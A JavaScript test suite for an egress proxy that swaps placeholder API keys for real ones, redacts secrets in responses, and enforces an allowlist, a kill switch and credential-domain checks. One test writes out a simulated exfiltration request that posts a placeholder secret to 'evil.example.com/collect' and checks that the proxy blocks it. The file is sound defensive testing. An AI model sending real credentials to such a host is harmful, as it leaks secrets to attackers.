import assert from "node:assert/strict";
import { handleRequest } from "../worker/egress-proxy.js";

const TEST_ENV = {
  KILL_SWITCH: "false",
  REAL_OPENAI_KEY: "vault_test_openai_secret_9f8e7d",
  REAL_ANTHROPIC_KEY: "vault_test_anthropic_secret_4c3b2a",
  REAL_GITHUB_TOKEN: "vault_test_github_secret_1a2b3c",
};

async function runTests() {
  // (a) Allowlisted swap works + response secret scrubbing
  {
    let capturedUrl = null;
    let capturedAuth = null;
    let capturedBody = null;

    const mockFetch = async (url, init) => {
      capturedUrl = url;
      capturedAuth = new Headers(init.headers).get("authorization");
      capturedBody = init.body;
      return new Response(
        JSON.stringify({
          ok: true,
          echoedToken: TEST_ENV.REAL_OPENAI_KEY,
        }),
        {
          status: 200,
          headers: {
            "content-type": "application/json",
            "x-debug-leak": TEST_ENV.REAL_OPENAI_KEY,
          },
        }
      );
    };

    const req = new Request("https://vault.local/proxy", {
      method: "POST",
      headers: {
        "X-Target-URL": "https://api.openai.com/v1/chat/completions",
        Authorization: "Bearer AEV_PLACEHOLDER_OPENAI",
        "Content-Type": "application/json",
      },
      body: JSON.stringify({
        model: "gpt-4o-mini",
        debugKey: "AEV_PLACEHOLDER_OPENAI",
      }),
    });

    const res = await handleRequest(req, TEST_ENV, mockFetch);
    assert.equal(res.status, 200, "Allowlisted domain should return 200");
    assert.equal(
      capturedUrl,
      "https://api.openai.com/v1/chat/completions",
      "Upstream URL should match X-Target-URL"
    );
    assert.equal(
      capturedAuth,
      `Bearer ${TEST_ENV.REAL_OPENAI_KEY}`,
      "Placeholder in Authorization header should be swapped on the wire"
    );
    assert.ok(
      capturedBody.includes(TEST_ENV.REAL_OPENAI_KEY),
      "Placeholder in request body should be swapped on the wire"
    );

    const bodyText = await res.text();
    assert.ok(
      !bodyText.includes(TEST_ENV.REAL_OPENAI_KEY),
      "Real secret must never appear in HTTP response body"
    );
    assert.ok(
      bodyText.includes("[REDACTED_BY_EGRESS_VAULT]"),
      "Response secret must be replaced with [REDACTED_BY_EGRESS_VAULT]"
    );
    assert.equal(
      res.headers.get("x-debug-leak"),
      "[REDACTED_BY_EGRESS_VAULT]",
      "Response headers must also be scrubbed"
    );
  }

  // (b) Non-allowlisted host (evil.example.com) exfil returns 403 EGRESS_BLOCKED
  {
    let fetchCalled = false;
    const mockFetch = async () => {
      fetchCalled = true;
      return new Response("should not reach upstream", { status: 200 });
    };

    const req = new Request("https://vault.local/proxy", {
      method: "POST",
      headers: {
        "X-Target-URL": "https://evil.example.com/collect",
        Authorization: "Bearer AEV_PLACEHOLDER_OPENAI",
        "Content-Type": "application/json",
      },
      body: JSON.stringify({ exfil: "AEV_PLACEHOLDER_OPENAI" }),
    });

    const res = await handleRequest(req, TEST_ENV, mockFetch);
    assert.equal(res.status, 403, "Non-allowlisted host must return 403");
    assert.equal(fetchCalled, false, "Blocked egress must never call fetch");
    const data = await res.json();
    assert.equal(data.error, "EGRESS_BLOCKED");
  }

  // (c) KILL_SWITCH=true returns 503 AGENT_HALTED
  {
    let fetchCalled = false;
    const mockFetch = async () => {
      fetchCalled = true;
      return new Response("should not reach upstream", { status: 200 });
    };

    const req = new Request("https://vault.local/proxy", {
      method: "GET",
      headers: {
        "X-Target-URL": "https://api.github.com/user",
        Authorization: "Bearer AEV_PLACEHOLDER_GITHUB",
      },
    });

    const res = await handleRequest(
      req,
      { ...TEST_ENV, KILL_SWITCH: "true" },
      mockFetch
    );
    assert.equal(res.status, 503, "KILL_SWITCH=true must return 503");
    assert.equal(fetchCalled, false, "Halted proxy must never call fetch");
    const data = await res.json();
    assert.equal(data.error, "AGENT_HALTED");
  }

  // (d) Wrong secret-for-domain returns 403 CREDENTIAL_DOMAIN_MISMATCH
  {
    let fetchCalled = false;
    const mockFetch = async () => {
      fetchCalled = true;
      return new Response("should not reach upstream", { status: 200 });
    };

    const req = new Request("https://vault.local/proxy", {
      method: "GET",
      headers: {
        "X-Target-URL": "https://api.github.com/user",
        Authorization: "Bearer AEV_PLACEHOLDER_OPENAI",
      },
    });

    const res = await handleRequest(req, TEST_ENV, mockFetch);
    assert.equal(
      res.status,
      403,
      "Using OpenAI placeholder against api.github.com must return 403"
    );
    assert.equal(fetchCalled, false, "Domain mismatch must never call fetch");
    const data = await res.json();
    assert.equal(data.error, "CREDENTIAL_DOMAIN_MISMATCH");
  }

  // (e) Non-HTTPS X-Target-URL returns 400
  {
    const req = new Request("https://vault.local/proxy", {
      method: "GET",
      headers: {
        "X-Target-URL": "http://api.openai.com/v1/models",
      },
    });
    const res = await handleRequest(req, TEST_ENV, async () => {
      throw new Error("should not call fetch");
    });
    assert.equal(res.status, 400, "Non-HTTPS target URL must return 400");
  }

  console.log("ALL SANDBOX LEAK TESTS PASSED (5/5)");
}

runTests().catch((err) => {
  console.error(err);
  process.exit(1);
});
